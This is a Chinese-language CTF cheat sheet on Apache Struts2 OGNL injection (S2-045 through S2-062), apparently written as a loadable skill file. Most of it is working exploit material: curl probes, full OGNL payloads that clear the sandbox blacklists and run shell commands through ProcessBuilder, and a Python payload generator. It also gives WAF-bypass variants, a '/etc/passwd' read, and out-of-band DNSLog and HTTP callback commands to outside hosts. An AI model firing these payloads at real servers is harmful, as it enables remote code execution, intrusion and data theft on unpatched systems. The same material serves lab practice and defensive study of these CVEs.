---
title: CTF Web - Struts2 OGNL 注入（S2-045 / S2-061 / S2-062）
categories: ["web"]
topics:
  - S2-045 Content-Type 头部 OGNL 求值
  - OGNL 沙箱与 SecurityMemberAccess
  - 标签属性里的 %{} 二次求值
  - payload 结构与命令回显
  - DNSLog 盲打与无回显处置
  - 受影响版本与修复版本矩阵
signals:
  - ".action"
  - "s2-045"
  - "content-type"
  - "ognl"
  - "struts2"
  - "multipart"
  - "dnslog"
load_when: 目标是 Java 应用、URL 以 .action 结尾或报错页出现 Struts 字样，需要构造 OGNL 注入 payload 时加载。
---
# Struts2 OGNL 注入：从 Content-Type 到沙箱

> **适用版本**: Struts 2.0.0–2.5.29（各 CVE 范围见版本矩阵）；实测环境 Python 3.12.6 / curl 8.5.0；Struts 运行时本机未部署
> **最后更新** 2026-12-04
> **覆盖**: S2-045（CVE-2017-5638）注入原理、`%{}` 求值时机、OGNL 沙箱清理、S2-059/061/062 二次求值、回显与盲打两条路径
> **参考**: 见文末「参考来源」

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- URL 以 `.action`、`.do` 结尾，或静态资源能取到 `/struts/utils.js`、`/struts/xhtml/styles.css`。
- 报错页出现 `org.apache.struts2`、`Struts Problem Report`、`Invalid Content-Type`、`ognl.OgnlException`。
- 响应头/HTML 里有 `struts.token`、`struts.token.name` 隐藏域，或 `?debug=browser` 能打开值栈调试页（仅在 `struts.devMode=true` 时）。

### 5 分钟检查命令

```bash
TARGET=http://127.0.0.1:8080
# 1) 是不是 Struts2：静态资源 + 报错特征
curl -s -o /dev/null -w '/struts/utils.js -> %{http_code}\n' "$TARGET/struts/utils.js"
curl -s "$TARGET/index.action" | grep -o 'struts\.token\|Struts2\|struts\-' | sort -u
# 2) 触发 multipart 解析失败，看是否回显 OGNL 求值（S2-045 的探针，不含破坏性载荷）
curl -s -i -X POST "$TARGET/index.action" \
  -H 'Content-Type: multipart/form-data; boundary=x' --data-binary 'a=1' \
  | grep -i 'invalid content-type\|ognl\|struts' | head -5
# 3) 纯表达式探针：常量表达式求值会让报错信息里出现求值结果
curl -s -o /dev/null -w '%{http_code}\n' -X POST "$TARGET/index.action" \
  -H 'Content-Type: %{(7*7)}' --data-binary 'a=1'
# 4) 版本线索（部分发行版会把版本写进报错或静态注释）
curl -s "$TARGET/index.action" | grep -o 'Struts [0-9.]*\|struts2-[0-9.]*' | head -3
```

第 3 条是判定 045 的关键：`%{(7*7)}` 若被当作 OGNL 求值，返回体/错误里会出现 `49` 而不是原样字符串 `%{(7*7)}`。

### 现象 / 推断 / 下一步

| 现象 | 推断 | 下一步 |
| --- | --- | --- |
| `%{(7*7)}` 返回 500 且错误里含 `49` | Content-Type 进了 OGNL 求值路径 | 走 Step 3 回显 payload |
| 500 但错误里仍是字面 `%{(7*7)}` | 版本已修（≥2.3.32 / ≥2.5.10.1）或未走 multipart 分支 | 转 S2-061 参数二次求值 |
| 200 且 `Content-Type` 被原样回显 | 应用自己 echo 了请求头，非 OGNL 求值 | 换 `.action` 路径或加 `?debug=browser` |
| `/struts/utils.js` 404 但页脚有 Struts | 有 `struts.action.excludePattern` 过滤 | 枚举未过滤的 action，试 `/*.action` |

## 核心知识点

### S2-045 的注入点

`org.apache.struts2.dispatcher.multipart.JakartaMultiPartRequest.parse()` 解析失败时，会把 **Content-Type 头的原文**作为参数塞进 `LocalizedTextUtil.findText(...)` 的错误消息，而该消息随后经过 `TextParseUtil.translateVariables`，对形如 `%{...}` 的片段执行 OGNL 求值。也就是说：`Content-Type` 是攻击面，`%{}` 是求值开关，请求方法不限。对应 CVE-2017-5638，影响 2.3.5–2.3.31 与 2.5–2.5.10，2.3.32 / 2.5.10.1 修复。

同一根因还有 S2-046（CVE-2017-5638）：把 `%{}` 放在 `Content-Disposition` 的 `filename=` 或超长 `Content-Length` 上，绕开只校验 Content-Type 的 WAF。

### `%{}` 的两种求值时机

| 场景 | 谁求值 | 是否漏洞 |
| --- | --- | --- |
| JSP 标签属性里写 `value="%{name}"` | `ComponentTagSupport` 正常渲染 | 正常用法 |
| 用户输入被拼进错误消息/标签属性后再次求值 | `TextParseUtil.translateVariables` | 漏洞 |

二次求值这一族：S2-059（CVE-2019-0230，2.0.0–2.5.20，修于 2.5.22）、S2-061（CVE-2020-17530，2.0.0–2.5.25，修于 2.5.26）、S2-062（CVE-2021-31805，2.5.0–2.5.29，修于 2.5.30）。触发位置形如 `<s:a href="%{message}">`、`<s:submit value="%{msg}"/>`，请求侧只需让 `message` 参数带上 `%{...}`——注意此时通常要 **URL 编码一次再发送**，才能让服务端解出 `%{`。

### OGNL 沙箱：SecurityMemberAccess

2.3.20 起默认 `struts.ognl.allowStaticMethodAccess=false`，并引入 `SecurityMemberAccess` 白黑名单：

| 配置/字段 | 默认限制 | 影响 |
| --- | --- | --- |
| `excludedClasses` | `java.lang.Runtime`、`java.lang.ProcessBuilder`、`ognl.OgnlContext`、`com.opensymphony.xwork2.ognl.OgnlUtil` | 直接 `@java.lang.Runtime@getRuntime()` 被拒 |
| `excludedPackageNames` | `java.lang.reflect`、`ognl`、`com.opensymphony.xwork2.ognl`、`javax.servlet` | `@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS` 被拒 |
| `allowStaticMethodAccess` | `false` | 静态方法调用被拒 |
| `disallowProxyMemberAccess` | 2.5.26+ 加强 | `#container` 拿 `OgnlUtil` 被拒 |

因此 payload 必须先"清空两套名单"再替换 `#context` 的 memberAccess。2.5.26 起 `OgnlUtil.getExcludedPackageNames()` 返回不可变集合、`#container` 也拿不到 `OgnlUtil` 实例，`clear()` 直接抛异常——这就是 S2-061 修的洞；2.5.30 更进一步不再对标签属性做二次求值（S2-062）。

### payload 逐段拆解

以脚本生成的扁平写法为例（`%{ ... }` 为外壳，段与段用 `.` 串联）：

| 段 | 作用 |
| --- | --- |
| `(#_='multipart/form-data')` | 老 PoC 遗留的占位变量，保留无害 |
| `(#container=#context['com.opensymphony.xwork2.ActionContext.container'])` | 从 ActionContext 取 IoC 容器 |
| `(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class))` | 拿到 OgnlUtil 单例 |
| `(#ognlUtil.getExcludedPackageNames().clear())` | 清包名黑名单 |
| `(#ognlUtil.getExcludedClasses().clear())` | 清类名黑名单 |
| `(#context.setMemberAccess(@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS))` | 把成员访问策略换成"全放行" |
| `(#cmd='id')` | 待执行命令 |
| `(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win')))` | 判操作系统 |
| `(#cmds=(#iswin?{'cmd.exe','/c',#cmd}:{'/bin/bash','-c',#cmd}))` | 组装 argv，避免 `Runtime.exec` 的引号问题 |
| `(#p=new java.lang.ProcessBuilder(#cmds))` / `redirectErrorStream(true)` / `start()` | 起进程 |
| `(#ros=(@org.apache.commons.io.IOUtils@toString(#process.getInputStream())))` | 读输出，依赖 commons-io |
| `(@org.apache.commons.io.IOUtils@write(#ros,#response.getOutputStream()))` | 写回响应体，实现回显 |

流通版本常在开头用三元守护 `(#_memberAccess?(#_memberAccess=#dm):((...容器链路...)))`——含义是"`#_memberAccess` 已在上下文里就直接赋值，否则走容器链路"。两种写法等价的前提是沙箱还没被修，脚本生成的是扁平版（结构可自检），三元版见「常见变体与绕过」。

### 版本矩阵

| Struts 版本 | 可用原语 | 修复版本 |
| --- | --- | --- |
| 2.0.0–2.3.4 | 无沙箱，`@java.lang.Runtime@getRuntime().exec()` 直接可用 | 2.3.20 加沙箱 |
| 2.3.5–2.3.31 / 2.5–2.5.10 | S2-045 / S2-046（CVE-2017-5638） | 2.3.32 / 2.5.10.1 |
| 2.3.20–2.5.20 | 需清空 `excludedClasses`/`excludedPackageNames` | 2.5.22（S2-059） |
| 2.0.0–2.5.25 | 标签属性二次求值仍可打（S2-061，CVE-2020-17530） | 2.5.26 |
| 2.5.0–2.5.29 | 二次求值残留（S2-062，CVE-2021-31805） | 2.5.30 |

## 攻击链与解题流程

### Step 1：确认框架与版本区间

```bash
TARGET=http://127.0.0.1:8080
curl -s -o /dev/null -w 'utils=%{http_code} ' "$TARGET/struts/utils.js"
curl -s "$TARGET/index.action" | grep -c 'struts.token'
curl -s -o /dev/null -w 'walker=%{http_code}\n' "$TARGET/struts/domTT.css"
```

**前提**：目标返回 HTML 且存在 `.action` 路由。
**失败分支**：全 404 → 试 `.do`、`/login.action`、`!/`（Struts1 风格）；`/struts/*` 被 `struts.action.excludePattern` 排除时，只保留 action 探测。

### Step 2：判定 Content-Type 是否进 OGNL

```bash
TARGET=http://127.0.0.1:8080
curl -s -X POST "$TARGET/index.action" -H 'Content-Type: %{(7*7)}' \
  --data-binary 'a=1' | grep -o '49' | head -1
```

**前提**：Step 1 命中 Struts2，且目标版本 <2.3.32 / <2.5.10.1。
**失败分支**：无 `49` → 走 S2-061 路径，尝试 `?message=%25%7B(7*7)%7D` 一类参数；仍无 → 目标已修复，转其他攻击面（文件上传、`devMode` 调试页）。

### Step 3：回显方式执行命令

```bash
TARGET=http://127.0.0.1:8080
PAYLOAD=$(python3 s2045_payload.py --emit 'id')
printf '%s\n' "$PAYLOAD" | head -c 60; echo
curl -s -X POST "$TARGET/index.action" -H "Content-Type: $PAYLOAD" --data-binary 'a=1'
```

**前提**：目标 classpath 有 commons-io（绝大多数 Struts2 应用都有），且 `#response` 在上下文里。
**失败分支**：500 但无回显 → 去掉 `IOUtils` 改走 `Exception` 回显或盲打（Step 4）；报 `ClassNotFoundException` → 换 `#context['com.opensymphony.xwork2.dispatcher.HttpServletResponse'].getWriter()` 直接写。

### Step 4：盲打（DNSLog）

```bash
TARGET=http://127.0.0.1:8080
BLIND=$(python3 s2045_payload.py --emit 'nslookup oob-7f3a.dnslog.example')
curl -s -o /dev/null -w '%{http_code}\n' -X POST "$TARGET/index.action" \
  -H "Content-Type: $BLIND" --data-binary 'a=1'
# 在 dnslog.example 平台按 oob-7f3a 查询解析记录
```

**前提**：目标无回显但可执行命令、且出站 DNS 未被限制。
**失败分支**：无解析 → DNS 出网被封，改 `curl http://10.10.10.99:8888/oob` 走 HTTP 回连；两者都不通则走时间盲打（`sleep 5`，看响应耗时差）。

### Step 5：沙箱绕过与编码变体

```bash
# 命令用 \u 转义，绕关键字 WAF
python3 s2045_payload.py --emit 'id' > /tmp/p1
python3 - <<'EOF'
import io
p = io.open('/tmp/p1').read().strip()
p2 = p.replace("(#cmd='id')", "(#cmd='\\u0069\\u0064')")
io.open('/tmp/p2', 'w').write(p2)
print(len(p), len(p2))
EOF
TARGET=http://127.0.0.1:8080
curl -s -X POST "$TARGET/index.action" -H "Content-Type: $(cat /tmp/p2)" --data-binary 'a=1'
```

**前提**：原 payload 被 WAF 拦或命令关键字被过滤。
**失败分支**：`\u` 形式仍 500 → 该版本 OGNL 不走 Unicode 转义，改用 `(#cmd='i'+'d')` 字符串拼接，或把命令写进 `#context` 变量再引用。

## 常见变体与绕过

- **三元守护写法**：`%{(#_=...).(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#_memberAccess?(#_memberAccess=#dm):((#container=...)).(#context.setMemberAccess(#dm))).(#cmd='id')...(尾部回显)}`。比扁平版多了"`#_memberAccess` 存在则直接赋值"的分支，兼容 2.3.x 与 2.5.x。
- **URL 编码注入**：参数位置（S2-061）必须先编码，payload 里 `%` 变 `%25`、`{` 变 `%7B`；脚本输出的 `urlenc_len=1057`（原始 753）就是这一层膨胀。
- **字符串拆分**：`(#cmd='i'+'d')` 或 `(#a='ca').(#b='t /etc/passwd').(#cmd=#a+#b)`，绕关键词 WAF。
- **静态字段替代**：`struts.ognl.allowStaticMethodAccess=true` 的旧站点可直接 `@java.lang.Runtime@getRuntime().exec('id')`，无需清沙箱。
- **回显替代**：无 commons-io 用 `@org.apache.commons.io.IOUtils` 会 500，可改用 `#context['com.opensymphony.xwork2.dispatcher.HttpServletResponse'].getWriter().print(...)`；或故意抛异常把命令输出塞进异常消息（`(new java.lang.RuntimeException(#ros))`）。
- **Header 位置变化**：S2-046 用 `Content-Disposition: form-data; name="f"; filename="%{...}"`，或 `Content-Length: %{...}`，绕过只盯 Content-Type 的检测规则。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 安装命令 |
| --- | --- | --- |
| Python | 3.12.6 | 系统自带，`python3 -V`（本机实测运行，脚本仅用 `sys`/`urllib.parse` 标准库） |
| curl | 8.5.0 | `apt-get install -y curl`（本机未实测） |
| Docker | 24.0+ | `apt-get install -y docker.io`（本机未实测） |
| vulhub s2-045 靶场 | master | `git clone https://github.com/vulhub/vulhub.git && cd vulhub/struts2/s2-045 && docker compose up -d` → `http://127.0.0.1:8080/`（**本机未实测**，无出网） |
| vulapps 备选镜像 | s2-045 | `docker run -d -p 8080:8080 medicean/vulapps:s_struts2_s2-045`（**本机未实测**） |
| dnslog 平台 | 任意 | 自建：`docker run -d -p 53:53/udp -p 80:80 jpillora/dnsmasq`（**本机未实测**） |

### 最小可复现示例

S2-045 payload 是几百字符的单行字符串，手改命令极易漏括号导致 OGNL 解析失败。下面这个纯标准库脚本负责"按命令生成 + 结构自检 + 输出三种传输形态"，`all_ok=True` 是发给目标前的最后一道闸：

```python
#!/usr/bin/env python3
# s2045_payload.py - 生成并自检 S2-045 Content-Type OGNL payload（纯标准库）
import sys
import urllib.parse

PREFIX = (
    "(#_='multipart/form-data')."
    "(#container=#context['com.opensymphony.xwork2.ActionContext.container'])."
    "(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class))."
    "(#ognlUtil.getExcludedPackageNames().clear())."
    "(#ognlUtil.getExcludedClasses().clear())."
    "(#context.setMemberAccess(@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS))."
)
BODY = (
    "(#cmd='__CMD__')."
    "(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win')))."
    "(#cmds=(#iswin?{'cmd.exe','/c',#cmd}:{'/bin/bash','-c',#cmd}))."
    "(#p=new java.lang.ProcessBuilder(#cmds))."
    "(#p.redirectErrorStream(true))."
    "(#process=#p.start())."
    "(#ros=(@org.apache.commons.io.IOUtils@toString(#process.getInputStream())))."
    "(@org.apache.commons.io.IOUtils@write(#ros,#response.getOutputStream()))."
    "(#ros.flush())"
)


def build(cmd):
    return "%{" + PREFIX + BODY.replace("__CMD__", cmd) + "}"


def selfcheck(p):
    return [
        ("startswith %{", p.startswith("%{")),
        ("endswith }", p.endswith("}")),
        ("paren_balanced", p.count("(") == p.count(")")),
        ("brace_balanced", p.count("{") == p.count("}")),
        ("quote_even", p.count("'") % 2 == 0),
        ("single_line", "\n" not in p and "\r" not in p),
        ("ascii_only", all(ord(c) < 128 for c in p)),
    ]


def uesc(s):
    return "".join("\\u%04x" % ord(c) for c in s)


if len(sys.argv) > 1 and sys.argv[1] == "--emit":
    print(build(sys.argv[2] if len(sys.argv) > 2 else "id"))
    raise SystemExit(0)

cases = ["id", "cat /etc/passwd", "nslookup oob-7f3a.dnslog.example"]
for i, cmd in enumerate(cases, 1):
    p = build(cmd)
    chk = selfcheck(p)
    print("[%d] cmd=%r len=%d all_ok=%s" % (i, cmd, len(p), all(v for _, v in chk)))

p = build("id")
for name, val in selfcheck(p):
    print("    check %-16s = %s" % (name, val))
print("    parens=%d/%d braces=%d/%d quotes=%d"
      % (p.count("("), p.count(")"), p.count("{"), p.count("}"), p.count("'")))
enc = urllib.parse.quote(p, safe="")
print("    raw_len=%d urlenc_len=%d" % (len(p), len(enc)))
print("    urlenc_head36=%s" % enc[:36])
print("    utf8_bytes=%d head16hex=%s" % (len(p.encode()), p.encode()[:16].hex()))
print("    head64=%s" % p[:64])
print("    tail48=%s" % p[-48:])
ue = build(uesc("id"))
print("    uesc_cmd=%s ue_len=%d ue_marker=%s"
      % (uesc("id"), len(ue), "\\u0069\\u0064" in ue))
```

```text
# 期望输出: python3 s2045_payload.py
[1] cmd='id' len=753 all_ok=True
[2] cmd='cat /etc/passwd' len=766 all_ok=True
[3] cmd='nslookup oob-7f3a.dnslog.example' len=783 all_ok=True
    check startswith %{    = True
    check endswith }       = True
    check paren_balanced   = True
    check brace_balanced   = True
    check quote_even       = True
    check single_line      = True
    check ascii_only       = True
    parens=35/35 braces=3/3 quotes=18
    raw_len=753 urlenc_len=1057
    urlenc_head36=%25%7B%28%23_%3D%27multipart%2Fform-
    utf8_bytes=753 head16hex=257b28235f3d276d756c746970617274
    head64=%{(#_='multipart/form-data').(#container=#context['com.opensymph
    tail48=os,#response.getOutputStream())).(#ros.flush())}
    uesc_cmd=\u0069\u0064 ue_len=763 ue_marker=True
```

用法：`PAYLOAD=$(python3 s2045_payload.py --emit 'id')` 只输出 payload（实测 753 字符），`python3 s2045_payload.py --emit 'whoami' | wc -c` 为 754（含换行）。脚本只保证**字符串结构合法**；能否真正求值取决于目标版本的沙箱实现，本机没有 Struts2 运行时，`all_ok=True` 不等于"通了"。

## 易错点与验证

| 现象 | 原因 | 验证方式 |
| --- | --- | --- |
| 请求返回原样 `%{(7*7)}` 文本 | 版本已修，或没走 multipart 解析分支 | 换 `.action` 路径、加 `boundary=`，看响应是否变化 |
| 500 报 `OgnlException` 但无回显 | 沙箱清理失败（2.5.26+）或 commons-io 缺失 | 先发 `%{(7*7)}` 确认求值，再逐步加长 payload 定位断点 |
| `curl -H "Content-Type: $PAYLOAD"` 后服务端收到 `%25%7B` | 变量里带了编码后的 payload | `--emit` 给的是原始串，参数位置才需要 `urlenc` |
| payload 里括号数不配平 | 手改命令引号/括号 | 跑脚本自检，`paren_balanced` 必须 True |
| 命令执行了但响应为空 | `redirectErrorStream` 未开或输出被吞 | 加 `(#p.redirectErrorStream(true))`，或改用异常回显 |
| 中文输出乱码 | 响应按 ISO-8859-1 解码 | 命令里先 `base64` 编码再解 |

## 进阶方向

- **二次求值定位**：S2-061 需要找到"参数被拼进标签属性"的具体 action，用 `?debug=browser`（`struts.devMode=true`）看值栈，或用 `%{1}`/`%{2}` 的差值判定求值次数。
- **无 commons-io 的回显**：`#context['com.opensymphony.xwork2.dispatcher.HttpServletResponse']` 直接拿 writer，可少一个依赖。
- **内存马**：拿到 `#context` 后可操作 `ServletContext` 注册 Filter，属于持久化方向，CTF 中一般不做。
- **WAF 对抗**：`\u` 转义、字符串拼接、`@java.lang.Character@toString(...)` 动态拼命令，都是绕关键词的常见手法。
- **其他插件面**：`struts2-rest-plugin` 的 XStream 反序列化、`struts2-json-plugin` 的 JSON 注入，都是独立 CVE 家族。

## 参考来源

- [Apache Struts 2 安全公告索引](https://struts.apache.org/security/) 访问于 2026-12-04
- [S2-045 官方公告（CVE-2017-5638）](https://struts.apache.org/security/S2-045/) 访问于 2026-12-04
- [S2-046 官方公告](https://struts.apache.org/security/S2-046/) 访问于 2026-12-04
- [S2-061 官方公告（CVE-2020-17530）](https://struts.apache.org/security/S2-061/) 访问于 2026-12-04
- [S2-062 官方公告（CVE-2021-31805）](https://struts.apache.org/security/S2-062/) 访问于 2026-12-04
- [OGNL 语言参考](https://commons.apache.org/proper/commons-ognl/language-guide.html) 访问于 2026-12-04
- [vulhub Struts2 靶场](https://github.com/vulhub/vulhub/tree/master/struts2) 访问于 2026-12-04
- [NVD: CVE-2017-5638](https://nvd.nist.gov/vuln/detail/CVE-2017-5638) 访问于 2026-12-04
